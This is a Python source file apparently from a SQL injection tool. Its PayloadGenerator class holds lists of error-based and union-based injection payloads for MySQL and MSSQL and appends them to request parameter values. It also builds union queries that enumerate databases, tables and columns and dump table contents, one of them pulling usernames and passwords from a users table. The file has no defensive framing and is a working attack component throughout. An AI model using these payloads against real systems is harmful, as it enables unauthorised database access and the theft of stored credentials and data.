class PayloadGenerator:
    def __init__(self):
        self.payloads = {
            'error_based': {
                'mysql': [
                    "'",
                    "\"",
                    "' OR 1=1 -- ",
                    "' OR 'a'='a",
                    "' OR 1=1#",
                    "' OR 1=1 -- ",
                    "' OR /*",
                    "\" OR \"\"=\"",
                    "\" OR 1=1 -- ",
                    "' OR 1=1 IN BOOLEAN MODE -- "
                ],
                'mssql': [
                    "'",
                    "\"",
                    "' OR 1=1 --",
                    "\" OR 1=1 --",
                    "' OR 'x'='x",
                    "' OR 1=1; --",
                    "' OR @@version > 0 --",
                    "' OR USER_NAME() = 'dbo' --"
                ]
            },
            'union_based': {
                'mysql': [
                    "' UNION SELECT NULL-- ",
                    "' UNION SELECT NULL, NULL-- ",
                    "' UNION SELECT NULL, NULL, NULL-- ",
                    "' UNION SELECT 1,2,3,4,5,6-- ",
                    "' UNION SELECT CONCAT(0x3a,username,0x3a,password,0x3a) FROM users-- ",
                    "' UNION SELECT table_name FROM information_schema.tables-- "
                ],
                'mssql': [
                    "' UNION SELECT NULL--",
                    "' UNION SELECT NULL, NULL--",
                    "' UNION SELECT NULL, NULL, NULL--",
                    "' UNION SELECT name FROM sysobjects WHERE xtype='U'--",
                    "' UNION SELECT table_name FROM information_schema.tables--"
                ]
            }
        }
    
    def generate(self, param_value):
        generated = []
        
        # Error-based payloads
        for db_type in self.payloads['error_based']:
            for payload in self.payloads['error_based'][db_type]:
                generated.append({
                    'payload': param_value + payload,
                    'type': f'error_based_{db_type}'
                })
        
        # Union-based payloads
        for db_type in self.payloads['union_based']:
            for payload in self.payloads['union_based'][db_type]:
                generated.append({
                    'payload': param_value + payload,
                    'type': f'union_based_{db_type}'
                })
        
        return generated
    
    def get_extraction_payload(self, db_type, data_type, db_name=None, table_name=None, columns=None):
        if data_type == 'databases':
            if db_type == 'mysql':
                return f"' UNION SELECT schema_name FROM information_schema.schemata-- "
            else:  # mssql
                return f"' UNION SELECT name FROM master..sysdatabases-- "
        
        elif data_type == 'tables':
            if db_type == 'mysql':
                return f"' UNION SELECT table_name FROM information_schema.tables WHERE table_schema='{db_name}'-- "
            else:  # mssql
                return f"' UNION SELECT table_name FROM information_schema.tables WHERE table_catalog='{db_name}'-- "
        
        elif data_type == 'columns':
            if db_type == 'mysql':
                return f"' UNION SELECT column_name FROM information_schema.columns WHERE table_schema='{db_name}' AND table_name='{table_name}'-- "
            else:  # mssql
                return f"' UNION SELECT column_name FROM information_schema.columns WHERE table_catalog='{db_name}' AND table_name='{table_name}'-- "
        
        elif data_type == 'dump':
            if columns:
                cols = ', '.join(columns)
                if db_type == 'mysql':
                    return f"' UNION SELECT CONCAT_WS(0x3a, {cols}) FROM {db_name}.{table_name}-- "
                else:  # mssql
                    return f"' UNION SELECT {cols} FROM {db_name}.dbo.{table_name}-- "
        
        return ""